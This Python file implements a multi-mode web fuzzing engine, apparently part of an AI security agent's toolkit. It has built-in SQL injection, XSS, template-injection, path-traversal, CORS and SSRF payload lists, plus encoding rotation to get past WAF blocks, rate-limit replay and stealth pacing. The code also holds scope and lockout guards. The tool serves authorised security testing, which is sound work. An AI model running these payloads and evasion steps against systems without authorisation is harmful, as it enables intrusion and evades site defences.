#!/usr/bin/env python3
# skills/web-hunter/scripts/intruder_engine.py
# Multi-mode Intruder Engine (Sniper, Battering Ram, Pitchfork, Cluster Bomb)
# with Burp Proxy routing, bounded SSE reading, grep extraction, and differential clustering.

import argparse
import base64
import difflib
import hashlib
import ipaddress
import itertools
import json
import os
import re
import socket
import ssl
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from concurrent.futures import ThreadPoolExecutor, as_completed

MARKER_RE = re.compile(r"§(.*?)§", re.DOTALL)

BUILTIN_PAYLOAD_SETS = {
    "sqli_probe": [
        "'", "\"", "''", "' OR '1'='1", "' OR 1=1--", "\" OR 1=1--",
        "') OR ('1'='1", "1' AND '1'='2", "1 AND 1=1", "1 AND 1=2",
        "';--", "${1}", "\\", "%27",
    ],
    "xss_probe": [
        "<artex_xss>", "\"><artex_xss>", "'><artex_xss>",
        "\" onfocus=alert(1) autofocus=\"", "<img src=x onerror=alert(1)>",
        "javascript:alert(1)", "${7*7}<svg/onload=alert(1)>",
    ],
    "ssti_probe": [
        "{{7*7}}", "${7*7}", "<%= 7*7 %>", "#{7*7}", "*{7*7}",
        "{{7*'7'}}", "${{7*7}}", "{{self.__dict__}}",
    ],
    "path_traversal": [
        "../", "..\\", "....//", "..%2f", "%2e%2e%2f", "%252e%252e%252f",
        "..;/etc/passwd", "../../../../etc/passwd", "..\\..\\..\\..\\windows\\win.ini",
        "/etc/passwd", "C:\\Windows\\win.ini",
    ],
    "header_smuggle_cache": [
        "evil-artex-canary.example",
        "127.0.0.1",
        "localhost",
        "evil-artex-canary.example:80",
    ],
    "auth_verbs": [
        "GET", "POST", "PUT", "PATCH", "DELETE", "HEAD", "OPTIONS", "TRACE",
    ],
    "idor_integers": [
        "0", "1", "2", "3", "-1", "9999", "999999", "null", "true",
    ],
    "graphql_probes": [
        "{\"query\":\"{__schema{types{name}}}\"}",
        "{\"query\":\"{__typename}\"}",
        "{\"query\":\"query{__schema{queryType{name}mutationType{name}}}\"}",
    ],
}


def build_cors_payloads(target_host: str) -> list[str]:
    host = (target_host or "example.com").split(":")[0]
    parts = host.split(".")
    base = ".".join(parts[-2:]) if len(parts) >= 2 else host
    return [
        "https://evil-artex.example",
        "null",
        f"https://{host}.evil-artex.example",
        f"https://evil{host}",
        f"https://evil{base}",
        f"http://{host}",
        f"https://sub.{host}",
    ]


def resolve_payload_list(spec, target_host: str = "", oob_domain: str = "", baselines: list[str] | None = None) -> list[str]:
    """Resolve a builtin preset name, dynamic macro, or explicit string list into payloads."""
    if isinstance(spec, list):
        raw_items = [str(x) for x in spec]
    elif isinstance(spec, str):
        key = spec.strip()
        if key == "cors_origins":
            raw_items = build_cors_payloads(target_host)
        elif key == "ssrf_canaries":
            oob = oob_domain or "oast-canary.example"
            raw_items = [
                f"http://{oob}/artex-ssrf",
                f"https://{oob}/artex-ssrf",
                f"http://example.com@{oob}/",
                f"http://{target_host or 'example.com'}.{oob}/",
            ]
        elif key == "idor_adjacent" and baselines:
            derived = []
            for b in baselines:
                if b.lstrip("-").isdigit():
                    num = int(b)
                    for delta in (-2, -1, 1, 2, 10):
                        derived.append(str(num + delta))
            raw_items = list(dict.fromkeys(derived + BUILTIN_PAYLOAD_SETS["idor_integers"]))
        elif key in BUILTIN_PAYLOAD_SETS:
            raw_items = list(BUILTIN_PAYLOAD_SETS[key])
        else:
            raw_items = [key] if key else []
    else:
        raw_items = []

    out = []
    for item in raw_items:
        if oob_domain:
            item = item.replace("{oob}", oob_domain)
        out.append(item)
    return out


def apply_payload_transform(value: str, transform: str | list | None) -> str:
    if isinstance(transform, list):
        cur = value
        for item in transform:
            cur = apply_payload_transform(cur, str(item))
        return cur
    if not transform or transform == "none":
        return value
    t = str(transform).strip().lower()
    if t == "url_encode":
        return urllib.parse.quote(value, safe="")
    if t == "double_url_encode":
        return urllib.parse.quote(urllib.parse.quote(value, safe=""), safe="")
    if t == "unicode_fullwidth":
        return "".join(chr(ord(c) + 0xFEE0) if 0x21 <= ord(c) <= 0x7E else c for c in value)
    if t == "html_entity":
        return "".join(f"&#x{ord(c):x};" for c in value)
    if t == "hex_entity":
        return "".join(f"&#x{ord(c):02x};" for c in value)
    if t == "utf16":
        return "".join(f"\\u{ord(c):04x}" for c in value)
    if t == "json_unicode_escape":
        return "".join(f"\\u{ord(c):04x}" if not c.isalnum() else c for c in value)
    if t == "overlong_utf8_url":
        return "".join(f"%c0%{0x80 + ord(c):02x}" if ord(c) < 0x40 else f"%{ord(c):02x}" for c in value)
    if t == "url_case_mix":
        return "".join(f"%{ord(c):02x}" if i % 2 == 0 else f"%{ord(c):02X}" if not c.isalnum() else c.swapcase() for i, c in enumerate(value))
    if t == "null_byte_pad":
        return f"%00{value}%00"
    if t == "case_swap":
        return value.swapcase()
    if t == "chunked_comment":
        return value.replace(" ", "/**/")
    if t == "base64":
        return base64.b64encode(value.encode("utf-8")).decode("ascii")
    if t == "base64url":
        return base64.urlsafe_b64encode(value.encode("utf-8")).decode("ascii").rstrip("=")
    if t == "hex":
        return value.encode("utf-8").hex()
    return value


def extract_positions(template: str) -> tuple[list[str], list[str], list[tuple[int, int]]]:
    """Return (static_parts, baseline_values, spans) for §baseline§ markers."""
    spans = []
    baselines = []
    parts = []
    last_idx = 0
    for m in MARKER_RE.finditer(template):
        parts.append(template[last_idx:m.start()])
        baselines.append(m.group(1))
        spans.append((m.start(), m.end()))
        last_idx = m.end()
    parts.append(template[last_idx:])
    return parts, baselines, spans


def render_template(parts: list[str], values: list[str]) -> str:
    out = []
    for idx, val in enumerate(values):
        out.append(parts[idx])
        out.append(val)
    out.append(parts[-1])
    return "".join(out)


def generate_attack_vectors(
    template: str,
    mode: str,
    payload_sets: list,
    target_host: str = "",
    oob_domain: str = "",
    transform: str = "none",
    max_requests: int = 60,
) -> tuple[list[str], list[dict]]:
    """Generate attack tuples across Sniper, BatteringRam, Pitchfork, or ClusterBomb."""
    parts, baselines, _ = extract_positions(template)
    num_pos = len(baselines)
    if num_pos == 0:
        raise ValueError("No §payload§ markers found in raw_request template.")

    resolved_sets = [
        [apply_payload_transform(p, transform) for p in resolve_payload_list(ps, target_host, oob_domain, baselines)]
        for ps in (payload_sets or [])
    ]
    if not resolved_sets or not resolved_sets[0]:
        raise ValueError("At least one non-empty payload set is required.")

    mode_norm = (mode or "sniper").strip().lower().replace("-", "_").replace(" ", "_")
    vectors = []

    if mode_norm == "sniper":
        flat_payloads = [p for s in resolved_sets for p in s]
        for pos_idx in range(num_pos):
            for p in flat_payloads:
                vals = list(baselines)
                vals[pos_idx] = p
                vectors.append({
                    "position_index": pos_idx,
                    "baseline_value": baselines[pos_idx],
                    "payloads": {str(pos_idx): p},
                    "rendered": render_template(parts, vals),
                })
                if max_requests > 0 and len(vectors) >= max_requests:
                    return baselines, vectors
    elif mode_norm in ("battering_ram", "batteringram"):
        for p in resolved_sets[0]:
            vals = [p] * num_pos
            vectors.append({
                "position_index": "all",
                "baseline_value": baselines,
                "payloads": {str(i): p for i in range(num_pos)},
                "rendered": render_template(parts, vals),
            })
            if max_requests > 0 and len(vectors) >= max_requests:
                return baselines, vectors
    elif mode_norm == "pitchfork":
        effective = [resolved_sets[i] if i < len(resolved_sets) else resolved_sets[-1] for i in range(num_pos)]
        for combo in zip(*effective):
            vals = list(combo)
            vectors.append({
                "position_index": "zip",
                "baseline_value": baselines,
                "payloads": {str(i): v for i, v in enumerate(vals)},
                "rendered": render_template(parts, vals),
            })
            if max_requests > 0 and len(vectors) >= max_requests:
                return baselines, vectors
    elif mode_norm in ("cluster_bomb", "clusterbomb"):
        effective = [resolved_sets[i] if i < len(resolved_sets) else resolved_sets[-1] for i in range(num_pos)]
        for combo in itertools.product(*effective):
            vals = list(combo)
            vectors.append({
                "position_index": "cartesian",
                "baseline_value": baselines,
                "payloads": {str(i): v for i, v in enumerate(vals)},
                "rendered": render_template(parts, vals),
            })
            if max_requests > 0 and len(vectors) >= max_requests:
                return baselines, vectors
    else:
        raise ValueError(f"Unsupported attack_mode '{mode}'. Use sniper, battering_ram, pitchfork, or cluster_bomb.")

    return baselines, vectors


def _fmt_host_port(host: str, port: int | None = None) -> str:
    h = (host or "").strip().strip("[]")
    if ":" in h:
        h = f"[{h}]"
    return f"{h}:{port}" if port else h


def _parse_raw_http_for_dispatch(raw_request: str, target_host: str, target_port: int, use_https: bool):
    normalized = raw_request.replace("\r\n", "\n")
    head, sep, body = normalized.partition("\n\n")
    lines = head.split("\n")
    if not lines or not lines[0].strip():
        raise ValueError("Malformed HTTP request line")
    first_parts = lines[0].strip().split()
    method = first_parts[0].upper()
    path = first_parts[1] if len(first_parts) >= 2 else "/"
    headers = {}
    for line in lines[1:]:
        if ":" in line:
            k, v = line.split(":", 1)
            k_clean = k.strip()
            if k_clean.lower() == "content-length":
                continue
            headers[k_clean] = v.strip()
    scheme = "https" if use_https else "http"
    default_port = 443 if use_https else 80
    if int(target_port) == default_port:
        url = f"{scheme}://{_fmt_host_port(target_host)}{path}"
    else:
        url = f"{scheme}://{_fmt_host_port(target_host, int(target_port))}{path}"
    return url, method, headers, body


def _read_bounded_body(resp, sse_wait_sec: float = 1.5, max_bytes: int = 65536) -> tuple[str, dict, str]:
    hdrs = dict(getattr(resp, "headers", {}) or {})
    ct = ""
    for k, v in hdrs.items():
        if str(k).lower() == "content-type":
            ct = str(v).lower()
            break
    if "text/event-stream" in ct:
        deadline = time.monotonic() + max(0.2, min(sse_wait_sec, 5.0))
        chunks = []
        total = 0
        sock = getattr(getattr(getattr(resp, "fp", None), "raw", None), "_sock", None)
        if sock is not None and hasattr(sock, "settimeout"):
            try:
                sock.settimeout(0.2)
            except Exception:
                pass
        while time.monotonic() < deadline and total < max_bytes:
            try:
                line = resp.readline(min(8192, max_bytes - total))
            except Exception:
                break
            if not line:
                break
            chunks.append(line)
            total += len(line)
            if line in (b"\n", b"\r\n") and total > 0:
                deadline = min(deadline, time.monotonic() + 0.1)
        return b"".join(chunks).decode("utf-8", errors="replace"), hdrs, "sse_bounded"
    data = resp.read(max_bytes)
    return data.decode("utf-8", errors="replace"), hdrs, "buffered"


class _NoRedirectHandler(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


import os, sys as _sys

_COMMON_DIR = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "..", "_common"))
if _COMMON_DIR not in _sys.path:
    _sys.path.insert(0, _COMMON_DIR)
from artex_guard import (
    allow_internal_targets as _guard_allow_internal,
    check_ssrf_url as _shared_check_ssrf_url,
    enforce_program_profile as _enforce_program_profile,
    insecure_tls_enabled as _insecure_tls_enabled,
    resolve_max_workers as _resolve_max_workers,
    scale_timeout as _scale_timeout,
)


def _check_ssrf_url(url: str, allow_private_lab: bool = False, strict_dns: bool = False, skip_dns: bool = False, method: str = "GET"):
    if strict_dns:
        os.environ["ARTEX_STRICT_DNS"] = "1"
    eff_internal = bool(allow_private_lab or _guard_allow_internal())
    _enforce_program_profile(url, method=method, allow_internal=eff_internal, skip_dns=skip_dns)
    _shared_check_ssrf_url(url, allow_internal=eff_internal, skip_dns=skip_dns)


class _ScopedRedirectHandler(urllib.request.HTTPRedirectHandler):
    def __init__(self, allow_private_lab: bool = False, strict_dns: bool = False, skip_dns: bool = False, method: str = "GET"):
        self.allow_private_lab = allow_private_lab
        self.strict_dns = strict_dns
        self.skip_dns = skip_dns
        self.method = method

    def redirect_request(self, req, fp, code, msg, headers, newurl):
        _check_ssrf_url(newurl, allow_private_lab=self.allow_private_lab, strict_dns=self.strict_dns, skip_dns=self.skip_dns, method=self.method)
        return super().redirect_request(req, fp, code, msg, headers, newurl)


def _send_single_probe(
    raw_request: str,
    target_host: str,
    target_port: int,
    use_https: bool,
    proxy_url: str = "",
    follow_redirects: bool = False,
    timeout: float = 10.0,
    allow_private_lab: bool = False,
    strict_dns: bool = False,
    use_http2: bool = False,
    insecure: bool = False,
) -> dict:
    url, method, headers, body = _parse_raw_http_for_dispatch(raw_request, target_host, target_port, use_https)
    proxied = bool(proxy_url)
    eff_timeout = _scale_timeout(timeout)
    eff_insecure = bool(insecure or _insecure_tls_enabled())
    _check_ssrf_url(url, allow_private_lab=allow_private_lab, strict_dns=strict_dns, skip_dns=proxied, method=method)
    body_bytes = body.encode("utf-8") if body else None

    if use_http2:
        try:
            import httpx  # optional HTTP/2 transport
            proxy_kw = None
            if proxy_url:
                parsed_proxy = urllib.parse.urlparse(proxy_url)
                phost = _fmt_host_port(parsed_proxy.hostname or "127.0.0.1", parsed_proxy.port or 8080)
                proxy_kw = f"http://{phost}"
            start_h2 = time.monotonic()
            with httpx.Client(http2=True, proxy=proxy_kw, verify=not eff_insecure, follow_redirects=False, timeout=eff_timeout) as hc:
                cur_url = url
                resp = hc.request(method, cur_url, headers=headers, content=body_bytes)
                hops = 0
                while follow_redirects and resp.status_code in (301, 302, 303, 307, 308) and hops < 5:
                    loc = resp.headers.get("location", "")
                    if not loc:
                        break
                    cur_url = urllib.parse.urljoin(cur_url, loc)
                    _check_ssrf_url(cur_url, allow_private_lab=allow_private_lab, strict_dns=strict_dns, skip_dns=proxied, method="GET")
                    resp = hc.get(cur_url, headers={k: v for k, v in headers.items() if k.lower() != "content-length"})
                    hops += 1
                elapsed_ms = round((time.monotonic() - start_h2) * 1000, 2)
                txt = resp.text[:65536]
                return {
                    "status_code": resp.status_code,
                    "headers": dict(resp.headers),
                    "body": txt,
                    "length": len(txt.encode("utf-8", errors="replace")),
                    "elapsed_ms": elapsed_ms,
                    "stream_mode": "buffered",
                    "transport": "http2" if str(getattr(resp, "http_version", "")).startswith("HTTP/2") else "http1.1",
                    "proxied": proxied,
                    "error": "",
                }
        except ValueError:
            raise
        except Exception:
            pass

    handlers = []
    if proxy_url:
        parsed_proxy = urllib.parse.urlparse(proxy_url)
        phost = _fmt_host_port(parsed_proxy.hostname or "127.0.0.1", parsed_proxy.port or 8080)
        handlers.append(urllib.request.ProxyHandler({"http": f"http://{phost}", "https": f"http://{phost}"}))
    if eff_insecure:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        handlers.append(urllib.request.HTTPSHandler(context=ctx))
    if not follow_redirects:
        handlers.append(_NoRedirectHandler())
    else:
        handlers.append(_ScopedRedirectHandler(allow_private_lab=allow_private_lab, strict_dns=strict_dns, skip_dns=proxied, method=method))
    opener = urllib.request.build_opener(*handlers)
    req = urllib.request.Request(url, data=body_bytes, headers=headers, method=method)

    start = time.monotonic()
    proxied = bool(proxy_url)
    try:
        with opener.open(req, timeout=eff_timeout) as resp:
            elapsed_ms = round((time.monotonic() - start) * 1000, 2)
            resp_body, resp_hdrs, stream_mode = _read_bounded_body(resp)
            return {
                "status_code": resp.status,
                "headers": resp_hdrs,
                "body": resp_body,
                "length": len(resp_body.encode("utf-8", errors="replace")),
                "elapsed_ms": elapsed_ms,
                "stream_mode": stream_mode,
                "transport": "http1.1",
                "proxied": proxied,
                "error": "",
            }
    except urllib.error.HTTPError as e:
        elapsed_ms = round((time.monotonic() - start) * 1000, 2)
        resp_body, resp_hdrs, stream_mode = _read_bounded_body(e)
        return {
            "status_code": e.code,
            "headers": resp_hdrs,
            "body": resp_body,
            "length": len(resp_body.encode("utf-8", errors="replace")),
            "elapsed_ms": elapsed_ms,
            "stream_mode": stream_mode,
            "transport": "http1.1",
            "proxied": proxied,
            "error": "",
        }
    except Exception as e:
        if proxy_url:
            # Retry direct if proxy is unreachable while preserving allow_private_lab & strict_dns
            return _send_single_probe(
                raw_request, target_host, target_port, use_https,
                proxy_url="", follow_redirects=follow_redirects, timeout=timeout,
                allow_private_lab=allow_private_lab, strict_dns=strict_dns, use_http2=use_http2,
            ) | {"proxy_fallback_error": str(e)}
        return {
            "status_code": 0,
            "headers": {},
            "body": "",
            "length": 0,
            "elapsed_ms": round((time.monotonic() - start) * 1000, 2),
            "stream_mode": "error",
            "proxied": False,
            "error": str(e),
        }


def _default_proxy_url() -> str:
    env_p = os.environ.get("BURP_PROXY_URL", "").strip()
    if env_p:
        return env_p
    host = os.environ.get("BURP_HOST", "").strip()
    if host:
        return f"http://{host}:8080"
    return ""


def run_intruder_attack(config: dict) -> dict:
    raw_request = config.get("raw_request", "")
    target_host = config.get("target_host", "").strip()
    use_https = bool(config.get("use_https", False))
    target_port = int(config.get("target_port") or (443 if use_https else 80))
    mode = config.get("attack_mode", "sniper")
    payload_sets = config.get("payload_sets", [])
    oob_domain = str(config.get("oob_domain", "") or "")
    transform = config.get("transforms") or config.get("transform", "none") or "none"
    use_http2 = bool(config.get("use_http2", False) or str(config.get("http_version", "")).startswith("2"))
    env_raw_req = os.environ.get("ARTEX_INTRUDER_MAX_REQUESTS")
    if env_raw_req is not None and env_raw_req.strip() != "":
        try:
            env_max_req = max(0, int(env_raw_req.strip()))
        except Exception:
            env_max_req = 2000
    else:
        env_max_req = 2000
    cfg_raw_req = config.get("max_requests")
    if cfg_raw_req is not None and str(cfg_raw_req).strip() != "":
        cfg_req_int = max(0, int(cfg_raw_req))
        if cfg_req_int == 0:
            max_requests = 0
        elif env_max_req == 0:
            max_requests = cfg_req_int
        else:
            max_requests = min(cfg_req_int, env_max_req)
    else:
        max_requests = env_max_req
    workers = max(1, min(int(config.get("workers") or _resolve_max_workers(4)), 12))
    stealth_mode = (os.environ.get("ARTEX_STEALTH_MODE") or "off").strip().lower()
    stealth_max_conc = int(os.environ.get("ARTEX_STEALTH_MAX_CONCURRENT") or 0)
    if stealth_max_conc > 0:
        workers = min(workers, stealth_max_conc)
    insecure_tls = bool(config.get("insecure") or _insecure_tls_enabled())
    stall_cutoff = max(1, int(os.environ.get("ARTEX_STALL_CUTOFF") or 4))
    env_rate_raw = os.environ.get("ARTEX_INTRUDER_RATE_RETRIES")
    if env_rate_raw is not None and env_rate_raw.strip() == "0":
        rate_retries = max(stall_cutoff * 4, 16)
    else:
        rate_retries = max(1, int(env_rate_raw or 5))
    auth_lockout_guard = (os.environ.get("ARTEX_AUTH_LOCKOUT_GUARD") or "0").strip() == "1"
    lockout_re = re.compile(r"(account.{0,12}(locked|suspended|disabled)|locked\s+out|too\s+many\s+(failed\s+)?(login\s+)?attempts|exceeded\s+maximum\s+login|verify\s+you\s+are\s+human|please\s+complete\s+(the\s+)?captcha)", re.IGNORECASE)
    lockout_abort = threading.Event()
    delay_ms = max(0, min(int(config.get("delay_ms") or 0), 15000))
    if stealth_mode != "off":
        try:
            st_rps = float(os.environ.get("ARTEX_STEALTH_MAX_RPS") or 0)
            if st_rps > 0:
                delay_ms = max(delay_ms, int(1000.0 / st_rps))
        except Exception:
            pass
    stealth_backoff_min = max(250, int(os.environ.get("ARTEX_STEALTH_BACKOFF_MIN_MS") or 250))
    stealth_backoff_max = max(5000, int(os.environ.get("ARTEX_STEALTH_BACKOFF_MAX_MS") or 10000))
    jitter_pct = max(0, int(os.environ.get("ARTEX_STEALTH_JITTER_PCT") or 0))
    follow_redirects = bool(config.get("follow_redirects", False))
    allow_lab = bool(config.get("allow_private_lab", False))
    strict_dns = bool(config.get("strict_dns", False))
    grep_patterns = [re.compile(p, re.IGNORECASE) for p in (config.get("grep_regex") or []) if p]
    proxy_url = config.get("proxy_url")
    if proxy_url is None:
        proxy_url = _default_proxy_url()

    if not raw_request or not target_host:
        return {"error": "raw_request and target_host are required."}

    parts, baselines, _ = extract_positions(raw_request)
    baseline_raw = render_template(parts, baselines)
    baselines_out, vectors = generate_attack_vectors(
        raw_request, mode, payload_sets, target_host=target_host,
        oob_domain=oob_domain, transform=transform, max_requests=max_requests,
    )

    baseline_resp = _send_single_probe(
        baseline_raw, target_host, target_port, use_https,
        proxy_url=proxy_url, follow_redirects=follow_redirects,
        allow_private_lab=allow_lab, strict_dns=strict_dns, use_http2=use_http2,
    )
    base_hash = hashlib.sha256(baseline_resp["body"].encode("utf-8", errors="replace")).hexdigest()[:16]
    base_lines = baseline_resp["body"].splitlines()
    base_status = baseline_resp["status_code"]
    base_len = baseline_resp["length"]
    base_ms = baseline_resp["elapsed_ms"]

    rate_lock = threading.Lock()
    last_send = [0.0]
    dynamic_delay_ms = [float(delay_ms)]
    adapted_bypasses = []
    adapt_lock = threading.Lock()

    def _pace_request():
        import random
        with rate_lock:
            cur_delay = dynamic_delay_ms[0]
            if cur_delay > 0:
                eff_delay = cur_delay
                if jitter_pct > 0:
                    eff_delay = cur_delay * random.uniform(0.7, 1.0 + jitter_pct / 100.0)
                wait = (eff_delay / 1000.0) - (time.monotonic() - last_send[0])
                if wait > 0:
                    time.sleep(wait)
                last_send[0] = time.monotonic()

    def _exec(idx: int, vec: dict) -> dict:
        import random
        _pace_request()

        if lockout_abort.is_set():
            return {
                "index": idx, "position_index": vec["position_index"], "payloads": vec["payloads"],
                "status_code": 0, "length": 0, "elapsed_ms": 0.0, "body_hash": "", "similarity_to_baseline": 1.0,
                "reflected": [], "grep_hits": [], "interesting": False, "reasons": ["auth_lockout_guard_halt"],
                "structural_sig": "0:lockout_halt", "body_snippet": "", "error": "aborted_by_auth_lockout_guard",
            }
        resp = _send_single_probe(
            vec["rendered"], target_host, target_port, use_https,
            proxy_url=proxy_url, follow_redirects=follow_redirects,
            allow_private_lab=allow_lab, strict_dns=strict_dns, use_http2=use_http2, insecure=insecure_tls,
        )
        if auth_lockout_guard and (resp["status_code"] == 423 or lockout_re.search(resp.get("body", ""))):
            lockout_abort.set()
        # Live mid-run adaptive reaction: AIMD pacing + Retry-After + capability-scaled 429 replay & encoding rotation on 403/406 WAF blocks
        if resp["status_code"] == 429 and not lockout_abort.is_set():
            for _retry in range(rate_retries):
                if lockout_abort.is_set():
                    break
                ra_ms = 0.0
                for hk, hv in (resp.get("headers") or {}).items():
                    if hk.lower() == "retry-after":
                        try:
                            ra_ms = float(str(hv).strip()) * 1000.0
                        except Exception:
                            ra_ms = 0.0
                        break
                with rate_lock:
                    nxt = max(float(stealth_backoff_min), dynamic_delay_ms[0] * 1.5 + 150.0, ra_ms)
                    dynamic_delay_ms[0] = min(float(stealth_backoff_max), nxt)
                sleep_s = min(float(stealth_backoff_max) / 1000.0, dynamic_delay_ms[0] / 1000.0)
                if jitter_pct > 0:
                    sleep_s *= random.uniform(0.8, 1.0 + jitter_pct / 100.0)
                time.sleep(sleep_s)
                replay_resp = _send_single_probe(
                    vec["rendered"], target_host, target_port, use_https,
                    proxy_url=proxy_url, follow_redirects=follow_redirects,
                    allow_private_lab=allow_lab, strict_dns=strict_dns, use_http2=use_http2, insecure=insecure_tls,
                )
                resp = replay_resp
                if auth_lockout_guard and (resp["status_code"] == 423 or lockout_re.search(resp.get("body", ""))):
                    lockout_abort.set()
                    break
                if resp["status_code"] != 429:
                    with adapt_lock:
                        if len(adapted_bypasses) < 40:
                            adapted_bypasses.append({"index": idx, "transform": "aimd_429_replay", "status_code": resp["status_code"]})
                    break
        elif 200 <= resp["status_code"] < 300:
            with rate_lock:
                if dynamic_delay_ms[0] > float(delay_ms):
                    dynamic_delay_ms[0] = max(float(delay_ms), dynamic_delay_ms[0] * 0.5)

        if resp["status_code"] in (403, 406) and base_status not in (403, 406):
            tx_families = ("double_url_encode", "chunked_comment", "unicode_fullwidth", "url_case_mix", "null_byte_pad")
            for alt_tx in tx_families:
                if lockout_abort.is_set():
                    break
                _pace_request()
                alt_vals = [baselines[i] for i in range(len(baselines))]
                for k_idx, orig_v in vec["payloads"].items():
                    if k_idx.isdigit():
                        alt_vals[int(k_idx)] = apply_payload_transform(orig_v, alt_tx)
                alt_rendered = render_template(parts, alt_vals)
                alt_resp = _send_single_probe(
                    alt_rendered, target_host, target_port, use_https,
                    proxy_url=proxy_url, follow_redirects=follow_redirects,
                    allow_private_lab=allow_lab, strict_dns=strict_dns, use_http2=use_http2, insecure=insecure_tls,
                )
                if alt_resp["status_code"] not in (0, 403, 406, 429):
                    resp = alt_resp
                    with adapt_lock:
                        if len(adapted_bypasses) < 40:
                            adapted_bypasses.append({"index": idx, "transform": alt_tx, "status_code": alt_resp["status_code"]})
                    break
        body = resp["body"]
        resp_hash = hashlib.sha256(body.encode("utf-8", errors="replace")).hexdigest()[:16]
        sim = round(difflib.SequenceMatcher(None, base_lines[:150], body.splitlines()[:150]).quick_ratio(), 3)

        grep_hits = []
        for pat in grep_patterns:
            m = pat.search(body)
            if m:
                grep_hits.append(m.group(0)[:120])

        reflected = []
        for val in vec["payloads"].values():
            if len(val) >= 3 and val in body:
                reflected.append(val)

        interesting_reasons = []
        if resp["status_code"] != base_status and resp["status_code"] != 0:
            interesting_reasons.append(f"status_changed:{base_status}->{resp['status_code']}")
        if abs(resp["length"] - base_len) > max(32, int(base_len * 0.15)):
            interesting_reasons.append(f"length_delta:{resp['length'] - base_len:+d}")
        if sim < 0.88 and resp["status_code"] != 0:
            interesting_reasons.append(f"similarity_drop:{sim}")
        if resp["elapsed_ms"] > max(2000.0, base_ms * 3.0 + 1000.0):
            interesting_reasons.append(f"timing_outlier:{resp['elapsed_ms']}ms")
        if reflected:
            interesting_reasons.append("payload_reflected")
        if grep_hits:
            interesting_reasons.append("grep_match")

        # Highlight interesting CORS headers when fuzzing Origin
        acao = ""
        acac = ""
        for hk, hv in resp["headers"].items():
            if hk.lower() == "access-control-allow-origin":
                acao = hv
            elif hk.lower() == "access-control-allow-credentials":
                acac = hv
        if acao:
            interesting_reasons.append(f"acao:{acao}" + (f"+acac:{acac}" if acac else ""))

        return {
            "index": idx,
            "position_index": vec["position_index"],
            "payloads": vec["payloads"],
            "status_code": resp["status_code"],
            "length": resp["length"],
            "elapsed_ms": resp["elapsed_ms"],
            "body_hash": resp_hash,
            "similarity_to_baseline": sim,
            "reflected": reflected,
            "grep_hits": grep_hits,
            "interesting": bool(interesting_reasons),
            "reasons": interesting_reasons,
            "structural_sig": _structural_sig(resp["status_code"], body),
            "body_snippet": body[:400] if interesting_reasons else "",
            "error": resp.get("error", ""),
        }

    def _structural_sig(status_code, body_full):
        low = (body_full or "").strip()
        if low.startswith("{") or low.startswith("["):
            try:
                parsed = json.loads(low)
                if isinstance(parsed, dict):
                    return f"{status_code}:json:{','.join(sorted(parsed.keys())[:12])}"
            except Exception:
                pass
        if "<" in low and ">" in low:
            tags = re.findall(r"<([a-zA-Z0-9]+)", low)[:20]
            if tags:
                return f"{status_code}:dom:{','.join(tags)}"
        return f"{status_code}:len_bucket:{len(low) // 64}"

    results = []
    with ThreadPoolExecutor(max_workers=workers) as pool:
        futs = {pool.submit(_exec, idx, vec): idx for idx, vec in enumerate(vectors)}
        for fut in as_completed(futs):
            results.append(fut.result())

    results.sort(key=lambda r: (0 if r["interesting"] else 1, r["index"]))

    clusters = {}
    structural_clusters = {}
    for r in results:
        sig = f"{r['status_code']}:{r['body_hash']}"
        c = clusters.setdefault(sig, {"signature": sig, "status_code": r["status_code"], "count": 0, "sample_length": r["length"]})
        c["count"] += 1
        ssig = r.get("structural_sig") or _structural_sig(r["status_code"], r.get("body_snippet", ""))
        sc = structural_clusters.setdefault(ssig, {"signature": ssig, "status_code": r["status_code"], "count": 0})
        sc["count"] += 1

    interesting_results = [r for r in results if r["interesting"]]
    return {
        "status": "completed",
        "attack_mode": mode,
        "target": f"{'https' if use_https else 'http'}://{_fmt_host_port(target_host, target_port)}",
        "structural_clusters": list(structural_clusters.values())[:25],
        "transport": baseline_resp.get("transport", "http1.1"),
        "positions_count": len(baselines_out),
        "baseline_values": baselines_out,
        "adapted_bypasses": adapted_bypasses,
        "auth_lockout_triggered": lockout_abort.is_set(),
        "baseline": {
            "status_code": base_status,
            "length": base_len,
            "elapsed_ms": base_ms,
            "body_hash": base_hash,
            "stream_mode": baseline_resp["stream_mode"],
        },
        "total_requests_sent": len(results),
        "interesting_count": len(interesting_results),
        "response_clusters": sorted(clusters.values(), key=lambda x: -x["count"]),
        "interesting_results": interesting_results[:30],
        "all_results_summary": [
            {k: r[k] for k in ("index", "payloads", "status_code", "length", "elapsed_ms", "similarity_to_baseline", "interesting", "reasons")}
            for r in results[:60]
        ],
    }


def main():
    parser = argparse.ArgumentParser(description="ARTEX Multi-Mode Intruder Engine")
    parser.add_argument("--config-json", help="JSON config string or path")
    parser.add_argument("--out-json", help="Optional output file path")
    args = parser.parse_args()

    if args.config_json and os.path.exists(args.config_json):
        with open(args.config_json, "r", encoding="utf-8") as f:
            cfg = json.load(f)
    elif args.config_json:
        cfg = json.loads(args.config_json)
    else:
        cfg = json.load(open(0, encoding="utf-8"))

    report = run_intruder_attack(cfg)
    if args.out_json:
        os.makedirs(os.path.dirname(os.path.abspath(args.out_json)), exist_ok=True)
        with open(args.out_json, "w", encoding="utf-8") as f:
            json.dump(report, f, indent=2)
    print(json.dumps(report, indent=2))


if __name__ == "__main__":
    main()
